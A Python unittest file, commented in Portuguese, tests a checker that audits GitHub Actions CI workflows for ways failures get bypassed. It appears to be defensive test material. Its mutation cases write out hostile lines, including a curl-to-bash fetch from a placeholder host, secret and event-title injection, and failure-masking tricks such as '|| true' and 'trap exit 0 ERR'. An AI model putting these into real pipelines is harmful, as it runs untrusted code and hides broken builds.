"""Testes w3-73-ci3: bypasses de CI alem do ``|| true`` (7.3, offline).

O manifesto canonico declara o CI atual como ele e: 10 de 18 vetores
abertos (mascaramento, check vacuo, case sem default, runner
flutuante, instalacao de rede com privilegio, sem permissions, sem
pin, credencial persistida, qemu /dev/null). PASS e honestidade da
descricao, nunca CI verde nem autorizacao (NAO-FLASHABLE, HW=0,
G5 blocked). A proposta fecha 16/18; pin SHA e qemu real seguem
abertos de proposito (hash nao se inventa, kernel nao existe).
"""
import copy
import importlib.util
import json
import subprocess
import sys
import tempfile
import unittest
from pathlib import Path

ROOT = Path(__file__).resolve().parents[1]
LAB = ROOT / "lab/swarm/w3-73-ci3"
CHECKER = LAB / "check_ci3.py"
spec = importlib.util.spec_from_file_location("checker_w3_ci3", CHECKER)
checker = importlib.util.module_from_spec(spec)
spec.loader.exec_module(checker)

PASS = ["pass_canonico_bypass_declarado", "pass_tudo_fechado_sintetico"]
FAIL = {
    "fail_flashable": "flashable",
    "fail_authorizes_string_false": "authorizes_flash",
    "fail_verdict_flashable": "NAO-FLASHABLE",
    "fail_lane_errada": "lane",
    "fail_timeout_seis": "timeout_minutes",
    "fail_timeout_bool": "timeout_minutes",
    "fail_timeout_float": "float proibido",
    "fail_masking_inconsistente": "fail_closed inconsistente",
    "fail_g2_pass_vetor_aberto": "G2 pass exige",
    "fail_g3_pass_sem_pin": "G3 pass exige",
    "fail_g4_pass_devnull": "G4 pass exige",
    "fail_g5_pass": "G5",
    "fail_gate_pulado": "gate pulado",
    "fail_score_errado": "esperado 43",
    "fail_hw_maior_zero": "hw_percent",
    "fail_permissions_write": "permissions_status",
    "fail_pin_tag": "pinned inconsistente",
    "fail_trigger_pr_target": "pull_request_target",
    "fail_chave_extra_topo": "chaves exatas",
    "fail_job_duplicado": "ordem fixa",
    "fail_forbidden_faltando": "forbidden_actions",
    "fail_evidencia_rc1": "evidencia rc=0",
    "fail_qemu_timeout_61": "timeout_seconds",
    "fail_vetor_omitido": "vetores",
    "fail_vetor_ordem_trocada": "ordem fixa",
    "fail_vetor_mente_or_true": "inconsistente",
    "fail_vetor_mente_permissions": "inconsistente",
    "fail_vetor_mente_unpinned": "inconsistente",
    "fail_vetor_mente_qemu": "inconsistente",
    "fail_proposta_reabre_vetor": "reabre vetor fechado",
    "fail_vetor_status_invalido": "enum",
}


def load(nome):
    return json.loads((LAB / "fixtures" / f"{nome}.json").read_text())


def canon():
    return json.loads((LAB / "manifest.json").read_text())


class TestW373Ci3(unittest.TestCase):
    def test_manifesto_canonico_honesto_e_bloqueado(self):
        m = canon()
        self.assertEqual(checker.validate(m), [])
        self.assertEqual(m["claimed_verdict"], "NAO-FLASHABLE")
        self.assertIs(m["flashable"], False)
        self.assertIs(m["authorizes_flash"], False)
        self.assertEqual(m["score"], {"offline_percent": 43, "hw_percent": 0})
        abertos = [v["id"] for v in m["vectors"] if v["current"] == "open"]
        self.assertEqual(len(abertos), 10)
        prop_abertos = [v["id"] for v in m["vectors"]
                        if v["proposed"] == "open"]
        self.assertEqual(prop_abertos,
                         ["unpinned-action", "qemu-dev-null-no-marker"])
        gates = {g["id"]: g["status"] for g in m["gates"]}
        self.assertEqual(gates["G2"], "pending")
        self.assertEqual(gates["G3"], "pending")
        self.assertEqual(gates["G4"], "blocked")
        self.assertEqual(gates["G5"], "blocked")

    def test_fixtures_pass_e_sintetica_ainda_nao_flashable(self):
        for nome in PASS:
            with self.subTest(nome=nome):
                self.assertEqual(checker.validate(load(nome)), [])
        m = load("pass_tudo_fechado_sintetico")
        self.assertEqual(m["score"], {"offline_percent": 100, "hw_percent": 0})
        self.assertEqual(m["claimed_verdict"], "NAO-FLASHABLE")
        self.assertEqual(m["gates"][5]["status"], "blocked")

    def test_fixtures_fail_com_motivo(self):
        for nome, trecho in FAIL.items():
            with self.subTest(nome=nome):
                errs = checker.validate(load(nome))
                self.assertTrue(errs, nome)
                self.assertIn(trecho, " | ".join(errs))

    def test_minimo_12_fixtures_e_sem_orfa(self):
        arquivos = {p.stem for p in (LAB / "fixtures").glob("*.json")}
        self.assertGreaterEqual(len(arquivos), 12)
        self.assertEqual(arquivos, set(PASS) | set(FAIL))

    def test_proposta_passa_scanner(self):
        texto = (LAB / "proposed-mini-build.yml").read_text()
        self.assertEqual(checker.validate_workflow_text(texto), [])
        self.assertNotIn("||", texto)
        self.assertIn("persist-credentials: false", texto)
        self.assertIn("ubuntu-24.04", texto)

    def test_scanner_reprova_bypasses_alem_do_or_true(self):
        base = (LAB / "proposed-mini-build.yml").read_text()
        casos = {
            "or_colon": base.replace("bash -n \"$f\"", "bash -n \"$f\" || :"),
            "or_echo": base.replace("bash -n \"$f\"",
                                    "bash -n \"$f\" || echo ok"),
            "semicolon_echo": base.replace("bash -n \"$f\"",
                                           "bash -n \"$f\"; echo OK"),
            "set_plus_e": base.replace("set -euo pipefail",
                                       "set -euo pipefail\n          set +e"),
            "trap_exit": base.replace(
                "set -euo pipefail",
                "set -euo pipefail\n          trap 'exit 0' ERR"),
            "exit_zero": base.replace("esac", "exit 0\n          esac"),
            "background": base.replace("bash -n \"$f\"", "bash -n \"$f\" &"),
            "continue_expr": base.replace(
                "timeout-minutes: 5",
                "timeout-minutes: 5\n    continue-on-error: ${{ true }}"),
            "if_false": base.replace("timeout-minutes: 5",
                                     "timeout-minutes: 5\n    if: false"),
            "if_always": base.replace(
                "- name:", "- if: always()\n        name:", 1),
            "self_hosted": base.replace("ubuntu-24.04", "self-hosted"),
            "runner_latest": base.replace("ubuntu-24.04", "ubuntu-latest"),
            "shell_custom": base.replace(
                "timeout-minutes: 5",
                "timeout-minutes: 5\n    defaults:\n      run:\n"
                "        shell: bash {0}"),
            "uses_docker": base.replace("actions/checkout@v4",
                                        "docker://alpine:3.19"),
            "uses_local": base.replace("actions/checkout@v4",
                                       "./.github/actions/x"),
            "uses_cache": base.replace("actions/checkout@v4",
                                       "actions/cache@v4"),
            "sem_persist_false": base.replace(
                "        with:\n          persist-credentials: false\n", ""),
            "secrets": base.replace("PYTHONDONTWRITEBYTECODE: \"1\"",
                                    "X: ${{ secrets.FOO }}"),
            "event_injection": base.replace(
                "echo \"check desconhecido na matriz\"",
                "echo \"${{ github.event.issue.title }}\""),
            "curl_pipe": base.replace("command -v dtc",
                                      "curl -s https://example.invalid/x | bash"),
            "sudo_apt": base.replace("command -v dtc",
                                     "sudo apt-get install -y device-tree-compiler"),
            "trigger_workflow_run": base.replace(
                "on: [push, pull_request, workflow_dispatch]",
                "on: [workflow_run]"),
            "permissions_inline_write": base.replace(
                "permissions:\n  contents: read",
                "permissions: {contents: write}"),
            "permissions_job_write": base.replace(
                "    timeout-minutes: 5",
                "    timeout-minutes: 5\n    permissions:\n"
                "      contents: write"),
            "timeout_ausente": base.replace("    timeout-minutes: 5\n", ""),
            "timeout_seis": base.replace("timeout-minutes: 5",
                                         "timeout-minutes: 6"),
            "segundo_job_sem_timeout": base + (
                "  extra:\n    runs-on: ubuntu-24.04\n    steps:\n"
                "      - uses: actions/checkout@v4\n"
                "        with:\n          persist-credentials: false\n"),
            "chave_duplicada": base.replace(
                "permissions:\n  contents: read",
                "permissions:\n  contents: read\n"
                "permissions:\n  contents: write"),
            "case_sem_default": base.replace(
                "            *)\n              echo \"check desconhecido"
                " na matriz\" >&2\n              exit 1\n              ;;\n", ""),
            "find_sem_guarda": base.replace(
                "              (( ${#files[@]} > 0 ))\n", "", 1),
            "unittest_sem_guarda": base.replace(
                "; suite=unittest.TestLoader().discover('tests');"
                " assert suite.countTestCases() > 0, 'zero testes'", ""),
            "run_inline": base.replace("        run: |\n          set -euo pipefail",
                                       "        run: echo oi"),
            "sem_set_pipefail": base.replace("set -euo pipefail\n", ""),
            "qemu_devnull": base + (
                "# qemu\n"),
            "sem_marcador": base.replace("NAO-FLASHABLE", "OK"),
            "vazio": "",
        }
        # qemu de verdade: step com kernel /dev/null e echo OK
        casos["qemu_devnull"] = base.replace(
            "command -v dtc",
            "timeout 60 qemu-system-aarch64 -machine virt "
            "-kernel /dev/null; echo QEMU_SMOKE_OK")
        for nome, texto in casos.items():
            with self.subTest(nome=nome):
                self.assertTrue(checker.validate_workflow_text(texto), nome)

    def test_scanner_reprova_workflows_atuais(self):
        # Trechos fiéis aos workflows atuais do repo 7.3 (lidos na fonte).
        mini = (
            "name: mini-build\n"
            "on: [push, pull_request, workflow_dispatch]\n"
            "jobs:\n  mini:\n    runs-on: ubuntu-latest\n"
            "    timeout-minutes: 5\n    steps:\n"
            "      - uses: actions/checkout@v4\n"
            "      - run: |\n"
            "          case x in\n"
            "            python) python3 -m unittest discover -s tests || true;;\n"
            "          esac\n")
        qemu = (
            "name: qemu-smoke\non: [workflow_dispatch, pull_request]\n"
            "jobs:\n  qemu:\n    runs-on: ubuntu-latest\n"
            "    timeout-minutes: 3\n    steps:\n"
            "      - uses: actions/checkout@v4\n"
            "      - run: timeout 60 qemu-system-aarch64 -machine virt "
            "-kernel /dev/null || true; echo QEMU_SMOKE_OK\n")
        for nome, texto in (("mini", mini), ("qemu", qemu)):
            with self.subTest(nome=nome):
                self.assertTrue(checker.validate_workflow_text(texto))

    def test_mutacoes_fail_closed_em_memoria(self):
        mutacoes = [
            lambda m: m["jobs"][1].update(fail_closed=1),
            lambda m: m["vectors"][0].update(gate="G3"),
            lambda m: m["vectors"][0].update(extra="x"),
            lambda m: m["gates"][0]["evidence"][0].update(kind="workflow"),
            lambda m: m.update(score={"offline_percent": True,
                                       "hw_percent": 0}),
            lambda m: m["qemu"].update(machine="raspi4b"),
        ]
        for i, fn in enumerate(mutacoes):
            with self.subTest(i=i):
                m = copy.deepcopy(canon())
                fn(m)
                self.assertTrue(checker.validate(m))

    def test_cli_exit_codes_e_json_estrito(self):
        ok = subprocess.run(
            [sys.executable, "-B", str(CHECKER), str(LAB / "manifest.json"),
             str(LAB / "proposed-mini-build.yml")],
            capture_output=True, text=True)
        self.assertEqual(ok.returncode, 0, ok.stdout + ok.stderr)
        self.assertIn("NAO-FLASHABLE", ok.stdout)
        ruim = subprocess.run(
            [sys.executable, "-B", str(CHECKER),
             str(LAB / "fixtures/fail_vetor_mente_or_true.json")],
            capture_output=True, text=True)
        self.assertEqual(ruim.returncode, 1)
        uso = subprocess.run([sys.executable, "-B", str(CHECKER)],
                             capture_output=True, text=True)
        self.assertEqual(uso.returncode, 2)
        with tempfile.TemporaryDirectory() as td:
            for nome, conteudo in (("dup.json", '{"lane":"a","lane":"b"}'),
                                   ("nan.json", '{"lane":NaN}'),
                                   ("x.txt", "{}")):
                p = Path(td) / nome
                p.write_text(conteudo)
                r = subprocess.run([sys.executable, "-B", str(CHECKER), str(p)],
                                   capture_output=True, text=True)
                self.assertEqual(r.returncode, 1, nome)


if __name__ == "__main__":
    unittest.main()
